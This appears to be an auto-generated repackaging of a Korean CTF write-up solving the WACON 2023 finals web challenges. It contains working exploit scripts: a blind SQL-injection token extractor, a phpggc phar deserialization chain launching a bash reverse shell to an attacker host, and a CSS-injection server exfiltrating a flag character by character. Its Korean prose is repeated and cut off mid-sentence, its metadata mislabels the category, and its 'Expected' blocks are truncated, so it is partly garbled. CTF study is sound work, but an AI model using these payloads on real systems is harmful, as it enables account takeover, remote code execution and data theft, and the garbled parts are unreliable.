# WACON 2023 본선 All Web Write up + 후기

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44027AC8FE4E15B6`
> Repository: url/blog-sechack-kr-6af2dfc829
> Original path: https://blog.sechack.kr/127
> Source: https://blog.sechack.kr/127
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** Unknown
**Difficulty:** 

## Description

Sechack 2023. 9. 29. 03:24 System - START 반응형 System - END 일단 The Orange팀으로 나가서 청소년부 2등해서 상은 땄다. 요즘 포너블에서 웹으로 분야 전향하고 있어서 웹만 보고 있는데 대회 중에 진짜 빡겜했으면 웹 하나 더 풀 수 있었을거같기도 했는데 조금 아쉽다. 어차피 그거 풀어도 1등 못하는 점수였어서 딱히 미련은 없다. Codegate이후로 메이저 대회에서 웹만 주구장창 풀고, write up보고, 복기해보고 열심히 공부하기로 결심했었는데 BoB때문에 실천은 못하는중이다. 빨리 BoB끝나고 웹해킹만 해서 웹의 신이 되고싶다. 조금이라도 계획을 실천하고자 이번 WACON 2023 Final 청소년부에 출제된 모든 웹 문제를 업솔빙해봤다. 웹은 청소년부 일반부 문제 전부 같고 청소년부에 4문제, 일반부에 5문제가 출제되었다. 청소년부에 없고 일반부에만 있던 Operaaa문제는 일반부에서도 1팀밖에 못풀었고 심지어 WACON일반부는 국내가 아니라 국제대회라 유명한 국제팀들(perfect blue, Oops등)도 많이왔는데 1솔밖에 안나온거 보면 청소년부에 없는 문제기도 하고 내가 건들 레벨은 아직 아닌거같아서 해당 문제 빼고 못푼거 싹다 풀어보고 Write up을 작성한다.

## Concept

Sechack 2023. 9. 29. 03:24 System - START 반응형 System - END 일단 The Orange팀으로 나가서 청소년부 2등해서 상은 땄다. 요즘 포너블에서 웹으로 분야 전향하고 있어서 웹만 보고 있는데 대회 중에 진짜 빡겜했으면 웹 하나 더 풀 수 있었을거같기도 했는데 조금 아쉽다. 어차피 그거 풀어도 1등 못하는 점수였어서 딱히 미련은 없다. Codegate이후로 메이저 대회에서 웹만 주구장창 풀고, write up보고, 복기해보고 열심히 공부하기로 결심했었는데 BoB때문에 실천은 못하는중이다. 빨리 BoB끝나고 웹해킹만 해서 웹의 신이 되고싶다. 조금이라도 계획을 실천하고자 이번 WACON 2023 Final 청소년부에 출제된 모든 웹 문제를 업솔빙해봤다. 웹은 청소년부 일반부 문제 전부 같고 청소년부에 4문제, 일반부에 5문제가 출제되었다. 청소년부에 없고 일반부에만 있던 Operaaa문제는 일반부에서도 1팀밖에 못풀었고 심지어 WACON일반부는 국내가 아니라 국제대회라 유명한 국제팀들(perfect blue, Oops등)도 많이왔는데 1솔밖에 안나온거 보면 청소년부에 없는 문제기도 하고 내가 건들 레벨은 아직 아닌거같아서 해당 문제 빼고 못푼거 싹다 풀어보고 Write up을 작성한다.

## Objective

Reproduce the documented solution for WACON 2023 본선 All Web Write up + 후기 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Cha's eval
- funnyjs
- laracode
- laracode** (command 2)

## Tools

python, file, dig

## Phases

### analysis: **Cha's eval**

퍼블따고 나서 청소년부 2 ~ 3솔정도 예상했는데 조금 지나고나서 솔버 우루루 나오길래 뭐지 싶었는데 대회 끝나고보니까 우리팀에서 푼 방법은 언인텐이었고 매우매우 쉬운 인텐 풀이가 존재했다. 위는 run.php코드이다. submit.php에서 script와 header를 제출하면 그걸로 파일을 생성한뒤 run.php로 넘겨주고 run.php에서는 다시 그 파일을 읽어서 header를 세팅하고 script는 script태그 안에 넣어준다. 즉 원하는 header를 줄 수 있고 원하는 javascript를 실행시킬 수 있는 상태이다. run.php가 핵심로직이다. 위에 callback함수로 2초후에 실행되는 javascript보면 eval안에 플래그를 넣긴 하는데 사실상 주석이라 아무것도 실행이 안되기 때문에 javascript상에서 플래그를 가져오는건 불가능하다 판단했고 eval함수의 인자로 전달하는 flag값을 어떻게든 가져와야 한다고 판단했다. 그러려면 일단 eval함수를 cust

**Expected:** ">
                window.setTimeout(() => {
                    
                    let tester = 0, tmp = 0;
                    
                    
                    // no winning rac
...
Error.prepareStackTrace = (err, structuredStackTrace) => structuredStackTrace

eval = (code) => {
    const obj = {};
    Error.captureStackTrace(obj)
    console.log(obj.stack[1].getFunction() +

### analysis: **funnyjs**

bot이 있고 쿠키에 flag를 설정해주는걸 봐선 xss문제이다. 이 문제는 이게 전부이다. 여기서 xss하면 되는 문제다. 얼핏 보면 xss가 그냥 가능한것처럼 보이지만 Function의 인자로 전달한 javascript코드에서 에러가 나야 xss를 할 수 있게 된다. 저기서 에러를 띄울 방법은 구문 에러밖에 없는거같았고 그쪽으로 생각을 해봤다. 일차원적으로 생각하면 당연히 구문에러가 나면 script태그에 삽입되는 payload가 잘못된 javascript구문이라는 말이 되니까 xss도 안되는게 맞지만 javascript언어 특성을 잘 생각해보면 풀이가 보인다. javascript는 컴파일 언어가 아니라 인터프리터 언어라는 생각을 한번이라도 한다면 이 문제의 풀이는 바로 보인다. script태그 안의 javascript는 한줄한줄 실행하므로 다음줄에서 에러가 나더라도 이전 줄은 이미 실행된 상태이다. 하지만 Function의 인자로 줄때는 인자로 준 코드를 이용해서 함수를 만드는

**Expected:** #!/usr/bin/env node
const puppeteer = require('puppeteer')

const flag = process.env.FLAG || '<REDACTED_FLAG>';

async function visit(url){
	let browser;

	if(!/^https?:\/\//.test(url)){
		return;
	}

	try{
		browser = await puppeteer.launch({
		    pipe: true,
		    args: [
		        "--no-sandbox",
		        "--disable-setuid-sandbox",
		        "--js-flags=--noexpose_wasm,--jitless",
		        "--ignore-certificate-errors",
		    ],
		    executablePath: "/usr/bin/google-chrome-stable",
		    headless: 'new'
		});

		let page = await browser.newPage();

		await page.setCookie({
			httpOnly: false,
			name: 'FLAG',
			value: flag,
			domain: 'web',
			sameSite: 'Lax'
		});

		page = await browser.newPage();
		await page.goto(url,{ waitUntil: 'domcontentloaded', timeout: 2000 });
		await new Promise(r=>setTimeout(r,3000));
	}catch(e){ console.log(e) }
	<REDACTED_FLAG>catch(e){}
	process.exit(0)
}

visit(JSON.parse(process.argv[2]))
...

	
		funnyjs
	
	
		
			let payload = decodeURIComponent(document.location.hash.slice(1)).replaceAll(/<>/g,'');
			try{
				Function(payload);
			} catch(e){
				let scriptEl = document

### analysis: **laracode**

여기서부터는 대회가 끝나고 대략적인 풀이를 듣고 업솔빙해본 문제들이다. 이 문제까지는 진짜 빡집중했으면 풀었을수도 있었을거같은데 조금 아쉽다. 하지만 위에도 언급했듯이 이걸 푼다고 1등이 되는건 아니었기에... 그다지 미련은 없다. 이 문제는 Laravel이라는 Framework로 구현되어있는 문제이다. 그래서 해당 Framework를 공부하고 보지 않으면 많은 파일들 속에서 헤매면서 분석이 힘들어질 수 있다. 하지만 php코드를 읽을 줄 알고 django와 같은 다른 Web Framework를 접해본적이 있다면 충분히 감으로 구조 파악하면서 분석할 수 있는 문제이다. 일단 먼저 api들을 보면 기능이 굉장히 많은걸 알 수 있는데 admin만 사용 가능한 기능이 눈에 띈다. 수많은 기능들 중 취약점은 이 부분에서 터진다. password reset관련된 class인데 이 class안에 있는 find라는 함수는 전송한 이메일 인증 링크 전송 내역을(로직 컨셉상) 원하는 컬럼 기준으로

```python
import requests
import hashlib
import os
from tqdm import tqdm

s = requests.Session()

url = "http://{target_ip}"

sqli = "(select/**/case/**/when/**/{}/**/then/**/email/**/else/**/token/**/end/**/asc)/**/--/**/"
query = "ascii(substr((select/**/token/**/from/**/password_resets/**/where/**/email='admin@wacon.com'/**/limit/**/1/**/offset/**/1),{},1))={}"

a = ""
b = ""

while True:
    for i in range(4):
        s.post(url+"/api/password/create", data={"email":"admin@wacon.com"})
    a = s.post(url+"/api/password/find", data={"email":"admin@wacon.com", "order":sqli.format("1=1")}).json()[0]
    b = s.post(url+"/api/password/find", data={"email":"admin@wacon.com", "order":sqli.format("1=0")}).json()[0]
    if a != b:
        break

token = ""
for i in range(1, 61):
    for j in tqdm(range(0x20, 0x7f)):
        res = s.post(url+"/api/password/find", data={"email":"admin@wacon.com", "order":sqli.format(query.format(i, j))})
        if res.json()[0] == a:
            token += chr(j)
            print(token)
            break

res = s.post(url+"/api/password/reset", data={"email":"admin@wacon.com", "token":token, "password":"a"*10, "password_confirmation":"a"*10})
print(res.text)
```

**Expected:** get('/user', function (Request $request) {
//    return $request->user();
//});

# login / register
Route::post('login', 'API\PassportController@login');
Route::post('register', 'API\PassportController@register');

# password reset
Route::post('password/create', 'PasswordResetController@create');
Route::post('password/find', 'PasswordResetController@find');
Route::post('password/reset', 'PasswordResetController@reset');

# basic user endpoint
Route::group(['middleware' => 'auth:api'], function () {
    Route::post('get-details', 'API\Passpo
...
<?php

namespace App\Http\Controllers;

use App\Http\Controllers\Controller;
use Illuminate\Http\Request;
use App\Notifications\PasswordResetRequest;
use App\Notifications\PasswordResetSuccess;
u

### analysis: **laracode** (command 2)

여기서부터는 대회가 끝나고 대략적인 풀이를 듣고 업솔빙해본 문제들이다. 이 문제까지는 진짜 빡집중했으면 풀었을수도 있었을거같은데 조금 아쉽다. 하지만 위에도 언급했듯이 이걸 푼다고 1등이 되는건 아니었기에... 그다지 미련은 없다. 이 문제는 Laravel이라는 Framework로 구현되어있는 문제이다. 그래서 해당 Framework를 공부하고 보지 않으면 많은 파일들 속에서 헤매면서 분석이 힘들어질 수 있다. 하지만 php코드를 읽을 줄 알고 django와 같은 다른 Web Framework를 접해본적이 있다면 충분히 감으로 구조 파악하면서 분석할 수 있는 문제이다. 일단 먼저 api들을 보면 기능이 굉장히 많은걸 알 수 있는데 admin만 사용 가능한 기능이 눈에 띈다. 수많은 기능들 중 취약점은 이 부분에서 터진다. password reset관련된 class인데 이 class안에 있는 find라는 함수는 전송한 이메일 인증 링크 전송 내역을(로직 컨셉상) 원하는 컬럼 기준으로

```python
request('email'), 'password' => request('password')])){
            $user = Auth::user();
            $success['token'] =  $user->createToken('MyApp')->accessToken;
            return response()->json(['success' => $success], $this->successStatus);
        }
        else{
            return response()->json(['error'=>'Unauthorised'], 401);
        }
    }

    /**
     * Register api
     *
     * @return \Illuminate\Http\Response
     */
    public function register(Request $request)
    {
        $validator = Validator::make($request->all(), [
            'first_name' => 'required|alpha_num',
            'last_name' => 'required|alpha_num',
            'email' => 'required|email',
            'password' => 'required|min:10',
            'c_password' => 'required|same:password',
            'profile_pic' => 'image|mimes:jpeg,png,jpg,gif|max:2048'
        ]);

        if ($validator->fails()) {
            return response()->json(['error'=>$validator->errors()], 401);            
        }

        $input = $request->all();
        $file = $request->files->get('profile_pic');

        if(isset($file)){
            $filename = pathinfo($file->getClientOriginalName(), PATHINFO_FILENAME);
            $ext = pathinfo($file->getClientOriginalName(), PATHINFO_EXTENSION);
            $finalname = 'user_'.md5($input['email']).'.'.$ext;
            Storage::disk('uploads')->put($finalname, file_get_contents($file));
            $input['profile_pic'] = "/tmp".DIRECTORY_SEPARATOR.$finalname;
        }

        // Set default role to "user"
        $input['role'] = 'user';
        $input['password'] = bcrypt($input['password']);
        $user = User::create($input);
        $success['token'] =  $user->createToken('MyApp')->accessToken;
        $success['name'] =  $user->name;

        return response()->json(['success'=>$success], $this->successStatus);
    }

     /**
     * details api
     *
     * @return \Illuminate\Http\Response
     */
    public function validProfile(Request $request){
    
        $validator = Validator::make($request->all(), [
            'profile_pic' => 'required|string'
        ]);

        if ($validator->fails()) {
            return response()->json(['error'=>$validator->errors()], 401);            
        }

        $input = $request->all();
        $file = $input['profile_pic'];
        
        return response()->json(['md5_file' => @md5_file($file)], $this->successStatus);
    }

    /**
     * details api
     *
     * @return \Illuminate\Http\Response
     */
    public function getDetails()
    {
        $user = Auth::user();
        return response()->json(['success' => $user], $this->successStatus);
    }

}
```

**Expected:** get('/user', function (Request $request) {
//    return $request->user();
//});

# login / register
Route::post('login', 'API\PassportController@login');
Route::post('register', 'API\PassportController@register');

# password reset
Route::post('password/create', 'PasswordResetController@create');
Route::post('password/find', 'PasswordResetController@find');
Route::post('password/reset', 'PasswordResetController@reset');

# basic user endpoint
Route::group(['middleware' => 'auth:api'], function () {
    Route::post('get-details', 'API\Passpo
...
<?php

namespace App\Http\Controllers;

use App\Http\Controllers\Controller;
use Illuminate\Http\Request;
use App\Notifications\PasswordResetRequest;
use App\Notifications\PasswordResetSuccess;
u

### analysis: **laracode** (command 3)

여기서부터는 대회가 끝나고 대략적인 풀이를 듣고 업솔빙해본 문제들이다. 이 문제까지는 진짜 빡집중했으면 풀었을수도 있었을거같은데 조금 아쉽다. 하지만 위에도 언급했듯이 이걸 푼다고 1등이 되는건 아니었기에... 그다지 미련은 없다. 이 문제는 Laravel이라는 Framework로 구현되어있는 문제이다. 그래서 해당 Framework를 공부하고 보지 않으면 많은 파일들 속에서 헤매면서 분석이 힘들어질 수 있다. 하지만 php코드를 읽을 줄 알고 django와 같은 다른 Web Framework를 접해본적이 있다면 충분히 감으로 구조 파악하면서 분석할 수 있는 문제이다. 일단 먼저 api들을 보면 기능이 굉장히 많은걸 알 수 있는데 admin만 사용 가능한 기능이 눈에 띈다. 수많은 기능들 중 취약점은 이 부분에서 터진다. password reset관련된 class인데 이 class안에 있는 find라는 함수는 전송한 이메일 인증 링크 전송 내역을(로직 컨셉상) 원하는 컬럼 기준으로

```python
import requests
import hashlib
import os
from tqdm import tqdm

s = requests.Session()

url = "http://{target_ip}"

sqli = "(select/**/case/**/when/**/{}/**/then/**/email/**/else/**/token/**/end/**/asc)/**/--/**/"
query = "ascii(substr((select/**/token/**/from/**/password_resets/**/where/**/email='admin@wacon.com'/**/limit/**/1/**/offset/**/1),{},1))={}"

a = ""
b = ""

while True:
    for i in range(4):
        s.post(url+"/api/password/create", data={"email":"admin@wacon.com"})
    a = s.post(url+"/api/password/find", data={"email":"admin@wacon.com", "order":sqli.format("1=1")}).json()[0]
    b = s.post(url+"/api/password/find", data={"email":"admin@wacon.com", "order":sqli.format("1=0")}).json()[0]
    if a != b:
        break

token = ""
for i in range(1, 61):
    for j in tqdm(range(0x20, 0x7f)):
        res = s.post(url+"/api/password/find", data={"email":"admin@wacon.com", "order":sqli.format(query.format(i, j))})
        if res.json()[0] == a:
            token += chr(j)
            print(token)
            break

res = s.post(url+"/api/password/reset", data={"email":"admin@wacon.com", "token":token, "password":"a"*10, "password_confirmation":"a"*10})
print(res.text)
res = s.post(url+"/api/login", data={"email":"admin@wacon.com", "password":"a"*10})
token = <REDACTED_SECRET>"success"]["token"]
cmd = "bash -c \"bash -i >& /dev/tcp/{target_ip}/10070 0>&1\""
print(f"php -c php.ini ./phpggc/phpggc -pj sample.jpg Laravel/RCE8 system '{cmd}' > zzlol.jpg")
os.system(f"php -c php.ini ./phpggc/phpggc -pj sample.jpg Laravel/RCE8 system '{cmd}' > zzlol.jpg")
f = open("zzlol.jpg", "rb")
res = s.post(url+"/api/register", data={"first_name":"Sechack", "last_name":"Sechack", "email":"asdf15@gmail.com", "password":"a"*10, "c_password":"a"*10}, files={"profile_pic":f})
print(res.text)
res = s.post(url+"/api/valid-image", headers={"Authorization": f"Bearer {token}"}, data={"profile_pic":"phar:///tmp/user_" + hashlib.md5("asdf15@gmail.com".encode()).hexdigest() + ".jpg"})
print(res.text)
```

**Expected:** get('/user', function (Request $request) {
//    return $request->user();
//});

# login / register
Route::post('login', 'API\PassportController@login');
Route::post('register', 'API\PassportController@register');

# password reset
Route::post('password/create', 'PasswordResetController@create');
Route::post('password/find', 'PasswordResetController@find');
Route::post('password/reset', 'PasswordResetController@reset');

# basic user endpoint
Route::group(['middleware' => 'auth:api'], function () {
    Route::post('get-details', 'API\Passpo
...
<?php

namespace App\Http\Controllers;

use App\Http\Controllers\Controller;
use Illuminate\Http\Request;
use App\Notifications\PasswordResetRequest;
use App\Notifications\PasswordResetSuccess;
u

### analysis: **Cha's Note**

디스코드에 올라온 exploit code와 풀이 방법에 대한 내용을 참고하면서 풀어봤는데 진짜 감탄밖에 안나오는 문제다... 소스코드를 보면 노트 추가, 삭제, 검색 기능이 있는걸 볼 수 있다. 그리고 실제로 노트를 추가해보면 h1과 같은 tag injection이 되고 노트 작성 후에 지정한 url로 리다이렉트 할 수 있음을 확인할 수 있다. 한가지 특이한점은 이전에 쓴 노트 내용인 pastContent를 input태그의 value로 남겨둔다는 점이다. 하지만 content는 sanitize되어서 반환되고 매우 엄격하게 sanitize를 한다. custom_sanitize까지 만들어서 style, svg, class, src등을 추가로 필터링하는걸 볼 수 있다. 그리고 어찌어찌 우회해서 임의의 javascript를 실행한다 쳐도 csp에 막혀서 xss는 불가능하다. 하지만 custom_sanitize는 bypass할 수 있는데 https://stackoverflow.com/ques

```python
from flask import Flask, request

app = Flask(__name__)

flag = "ACON2023{"

@app.route('/')
def index():
    return "window.open('/child');"

@app.route('/child')
def child():
    return '''
    opener.location="http://web/?zz=zzlol";
    function sleep(ms) {
        return new Promise((r) => setTimeout(r, ms));
    }
    async function flagleak(){
        for(let i = 0; i '''

@app.route('/back')
def board():
    return "history.back(-1);"

@app.route('/flag')
def getflag():
    global flag
    flag = request.args.get("flag")
    print("W"+flag)
    if "}" in flag:
        open("flag.txt", "w").write("W"+flag)
        exit(0)
    return "zzlol"

@app.route('/deletenote')
def delete():
    return """

"""

@app.route('/leak')
def leak():
    global flag
    flagchr = "abcdefghijklmnopqrstuvwxyz0123456789_}"
    payload = ""
    for i in flagchr:
        payload += 'ainput[value*="'+flag+i+'"] { background: url("http://{target_ip}:10070/flag?flag='+flag+i+'"); }'
    return f"""

"""

app.run(host="0.0.0.0", port=10070)
```

**Expected:** const express = require("express");
const ejs = require('ejs')
const fs = require("fs");
const session = require("express-session");
const bodyParser = require("body-parser");
const { assert } = require("console");

const crypto = require("crypto");
const { sanitize } = require("./util");
const random_bytes = size => crypto.randomBytes(size).toString('hex');

const USER_DIR = '/user/'
const SHARE_DIR = './share/'
const FLAG_REGEX = /WACON2023{.*}/;

app = express();
app.set('view engine', 'ejs');

app.use('/share', express.static('share'));
app.use(bodyParser.urlencoded({ extended: false }));
app.use(
    session({
        cookie: { maxAge : 600000 },
        secret: <REDACTED_SECRET>,
    })
);

app.use((req, res, next) => {
    req.nonce = random_bytes(16);
	res.setHeader('Content-Security-Policy',`script-src 'nonce-${req.nonce}'; frame-src 'none'; object-src 'none'; style-src 'unsafe-inline' https://cdn.jsdelivr.net/npm/bulma@0.9.4/css/bulma.min.css`);
    res.setHeader("X-Content-Ty
...
app.get('/notes/get', (req, res) => {
    const { user, query } = req.session;
    const userDir = USER_DIR + user;
    const files = fs.readdirSync(userDir);

    const data = [];
    files.for

### analysis: **Cha's Note** (command 2)

디스코드에 올라온 exploit code와 풀이 방법에 대한 내용을 참고하면서 풀어봤는데 진짜 감탄밖에 안나오는 문제다... 소스코드를 보면 노트 추가, 삭제, 검색 기능이 있는걸 볼 수 있다. 그리고 실제로 노트를 추가해보면 h1과 같은 tag injection이 되고 노트 작성 후에 지정한 url로 리다이렉트 할 수 있음을 확인할 수 있다. 한가지 특이한점은 이전에 쓴 노트 내용인 pastContent를 input태그의 value로 남겨둔다는 점이다. 하지만 content는 sanitize되어서 반환되고 매우 엄격하게 sanitize를 한다. custom_sanitize까지 만들어서 style, svg, class, src등을 추가로 필터링하는걸 볼 수 있다. 그리고 어찌어찌 우회해서 임의의 javascript를 실행한다 쳐도 csp에 막혀서 xss는 불가능하다. 하지만 custom_sanitize는 bypass할 수 있는데 https://stackoverflow.com/ques

```python
import requests
import hashlib
from tqdm import tqdm

s = requests.Session()

url = "http://{target_ip}:31337"

req = s.get(url)
cookies = req.cookies.get_dict()
powhash = req.text[7:23]
print(powhash)

st = "0123456789abcdef"

for i in st:
    for j in tqdm(st):
        for k in st:
            for l in st:
                for m in st:
                    for n in st:
                        for o in st:
                            if hashlib.sha256((powhash+i+j+k+l+m+n+o).encode()).hexdigest()[:7] == "0"*7:
                                answer = i+j+k+l+m+n+o
                                print(answer)
                                print(s.post(url+"/api/report", cookies=cookies, json={"url":"//{target_ip}:10070", "pow":answer}).text)
                                exit(0)
```

**Expected:** const express = require("express");
const ejs = require('ejs')
const fs = require("fs");
const session = require("express-session");
const bodyParser = require("body-parser");
const { assert } = require("console");

const crypto = require("crypto");
const { sanitize } = require("./util");
const random_bytes = size => crypto.randomBytes(size).toString('hex');

const USER_DIR = '/user/'
const SHARE_DIR = './share/'
const FLAG_REGEX = /WACON2023{.*}/;

app = express();
app.set('view engine', 'ejs');

app.use('/share', express.static('share'));
app.use(bodyParser.urlencoded({ extended: false }));
app.use(
    session({
        cookie: { maxAge : 600000 },
        secret: <REDACTED_SECRET>,
    })
);

app.use((req, res, next) => {
    req.nonce = random_bytes(16);
	res.setHeader('Content-Security-Policy',`script-src 'nonce-${req.nonce}'; frame-src 'none'; object-src 'none'; style-src 'unsafe-inline' https://cdn.jsdelivr.net/npm/bulma@0.9.4/css/bulma.min.css`);
    res.setHeader("X-Content-Ty
...
app.get('/notes/get', (req, res) => {
    const { user, query } = req.session;
    const userDir = USER_DIR + user;
    const files = fs.readdirSync(userDir);

    const data = [];
    files.for

## Source

- Repository: `url/blog-sechack-kr-6af2dfc829`
- Path: `https://blog.sechack.kr/127`
- Commit: ``
- URL: https://blog.sechack.kr/127

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
